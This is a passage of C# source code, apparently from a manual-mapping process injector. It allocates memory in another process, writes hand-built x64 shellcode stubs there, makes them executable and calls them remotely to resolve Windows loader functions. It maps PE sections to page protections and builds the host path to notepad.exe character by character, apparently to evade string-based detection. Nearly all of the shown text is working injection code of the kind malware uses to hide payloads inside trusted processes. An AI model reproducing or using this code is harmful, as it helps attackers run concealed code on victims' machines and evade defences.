            NtWriteVm(hProcess, stubPtr, stub, so);
            NtProtVm(hProcess, stubPtr, (IntPtr)so, 0x20 /* RX */, out _);

            RemoteCall(hProcess, stubPtr, IntPtr.Zero);

            // Read back HMODULE then free the remote block
            byte[] res = new byte[8];
            NtReadVm(hProcess, new IntPtr(buf.ToInt64() + HMOD_OFF), res, 8);
            NtFreeVm(hProcess, buf);
            return new IntPtr(BitConverter.ToInt64(res, 0));
        }

        // LdrGetProcedureAddress(hMod, &ANSI_STRING, Ordinal, &funcPtr) in target process.
        // If name != null: pass ANSI_STRING and Ordinal=0.
        // If name == null: pass NULL string ptr and Ordinal=ord.
        //
        // Memory layout:
        //   [0x000] ANSI_STRING (16 bytes: Length, MaxLength, pad4, Buffer ptr)
        //   [0x010] char[256]   function name (256 bytes)
        //   [0x110] PVOID slot  8 bytes result
        //   [0x118] stub        96 bytes shellcode
        private static IntPtr RemoteLdrGetProcAddress(IntPtr hProcess, IntPtr pLdrGetPA,
            IntPtr hMod, string name, ushort ord)
        {
            const int ASTR_OFF = 0x000;
            const int ANAME_OFF= 0x010;
            const int FPTR_OFF = 0x110;
            const int STUB_OFF = 0x118;
            const int BLOCK_SZ = 0x1A0;

            IntPtr buf = NtAllocVm(hProcess, IntPtr.Zero, BLOCK_SZ, 0x04);
            if (buf == IntPtr.Zero) return IntPtr.Zero;

            byte[] block = new byte[BLOCK_SZ];

            ulong pastr = 0;
            uint  ordV  = ord;

            if (name != null)
            {
                byte[] abytes = System.Text.Encoding.ASCII.GetBytes(name);
                ushort alen   = (ushort)abytes.Length;
                ushort amaxl  = (ushort)(alen + 1);
                BitConverter.GetBytes(alen ).CopyTo(block, ASTR_OFF + 0);
                BitConverter.GetBytes(amaxl).CopyTo(block, ASTR_OFF + 2);
                ulong anameva = (ulong)(buf.ToInt64() + ANAME_OFF);
                BitConverter.GetBytes(anameva).CopyTo(block, ASTR_OFF + 8);
                Buffer.BlockCopy(abytes, 0, block, ANAME_OFF, Math.Min(abytes.Length, 255));
                pastr = (ulong)(buf.ToInt64() + ASTR_OFF);
                ordV  = 0;
            }

            NtWriteVm(hProcess, buf, block, BLOCK_SZ);

            ulong pfptr = (ulong)(buf.ToInt64() + FPTR_OFF);
            ulong pfn   = (ulong)pLdrGetPA.ToInt64();
            ulong hmodV = (ulong)hMod.ToInt64();

            byte[] stub = new byte[96];
            int so = 0;
            void S(byte b)   { stub[so++] = b; }
            void S8(ulong v) { for (int k = 0; k < 8; k++) stub[so++] = (byte)(v >> (k*8)); }
            void S4(uint v)  { for (int k = 0; k < 4; k++) stub[so++] = (byte)(v >> (k*8)); }

            // LdrGetProcedureAddress(HMODULE, PANSI_STRING, ULONG Ordinal, PVOID* FunctionAddress)
            // RCX=hMod, RDX=pastr(or 0), R8=ordinal, R9=&result
            S(0x48); S(0x83); S(0xEC); S(0x28);   // sub  rsp, 0x28
            S(0x48); S(0xB9); S8(hmodV);           // mov  rcx, hMod
            S(0x48); S(0xBA); S8(pastr);           // mov  rdx, pastr (0 if ordinal)
            S(0x49); S(0xB8); S8((ulong)ordV);     // mov  r8,  ordinal
            S(0x49); S(0xB9); S8(pfptr);           // mov  r9,  &result
            S(0x48); S(0xB8); S8(pfn);             // mov  rax, LdrGetProcedureAddress
            S(0xFF); S(0xD0);                      // call rax
            S(0x48); S(0x83); S(0xC4); S(0x28);   // add  rsp, 0x28
            S(0xC3);                                // ret

            IntPtr stubPtr = new IntPtr(buf.ToInt64() + STUB_OFF);
            NtWriteVm(hProcess, stubPtr, stub, so);
            NtProtVm(hProcess, stubPtr, (IntPtr)so, 0x20 /* RX */, out _);

            RemoteCall(hProcess, stubPtr, IntPtr.Zero);

            byte[] res = new byte[8];
            NtReadVm(hProcess, new IntPtr(buf.ToInt64() + FPTR_OFF), res, 8);
            NtFreeVm(hProcess, buf);
            return new IntPtr(BitConverter.ToInt64(res, 0));
        }

        // Map section characteristics to Win32 page protection flags
        private static uint SectionCharsToProt(uint chars)
        {
            bool r = (chars & 0x40000000) != 0;
            bool w = (chars & 0x80000000) != 0;
            bool x = (chars & 0x20000000) != 0;

            if (x && w) return 0x40; // PAGE_EXECUTE_READWRITE
            if (x && r) return 0x20; // PAGE_EXECUTE_READ
            if (x)      return 0x10; // PAGE_EXECUTE
            if (w)      return 0x04; // PAGE_READWRITE
            return 0x02;             // PAGE_READONLY
        }

        private static string ReadAsciiAtFileOff(byte[] pe, uint off)
        {
            if (off >= (uint)pe.Length) return null;
            int end = (int)off;
            while (end < pe.Length && pe[end] != 0) end++;
            if (end == (int)off) return null;
            return System.Text.Encoding.ASCII.GetString(pe, (int)off, end - (int)off);
        }

        private static string BuildHost()
        {
            var s = new char[] {
                'C',':','\\','W','i','n','d','o','w','s','\\',
                'S','y','s','t','e','m','3','2','\\',
                'n','o','t','e','p','a','d','.','e','x','e'
            };
            return new string(s);
        }
    }
}
